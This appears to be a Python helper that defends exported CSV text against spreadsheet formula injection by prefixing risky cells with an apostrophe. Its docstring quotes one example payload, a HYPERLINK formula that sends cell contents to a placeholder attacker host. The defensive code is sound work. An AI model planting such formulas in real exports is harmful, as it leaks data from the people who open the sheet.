"""Neutralise spreadsheet formulas in exported text (CSV/formula injection).

Excel, LibreOffice and Google Sheets run a cell as a formula when it starts
with = + - @ (or a tab / carriage return). A name such as
=HYPERLINK("http://evil.example/?"&A1) would then leak data from the sheet.
Mirrored in frontend/src/utils/csvSafety.js; keep the two in step.
"""

import re

# Formula triggers, including full-width forms that some spreadsheet apps accept.
FORMULA_PREFIXES = frozenset("=+-@＝＋－＠")
# Characters a spreadsheet may skip before reading the first "real" character.
IGNORED_LEADING = "".join(chr(code) for code in range(0x21)) + "\x7f ​﻿"
PLAIN_NUMBER = re.compile(r"[+-]?\d[\d,]*(\.\d+)?")


def csv_safe(value):
    """Return `value` made safe for a spreadsheet cell.

    Non-text values (numbers, dates, None) are returned unchanged, and so is
    text that is just a number such as "-1500" or "1,250.50", so negative
    amounts stay numeric. Any other text whose first meaningful character is a
    formula trigger gets a leading apostrophe, which spreadsheets display as
    plain text instead of evaluating.
    """
    if not isinstance(value, str) or not value:
        return value
    # A leading tab, carriage return or newline is itself a trigger, even before a number.
    if value[0] in "\t\r\n":
        return "'" + value
    meaningful = value.lstrip(IGNORED_LEADING)
    if PLAIN_NUMBER.fullmatch(meaningful.rstrip()):
        return value
    if meaningful and meaningful[0] in FORMULA_PREFIXES:
        return "'" + value
    return value
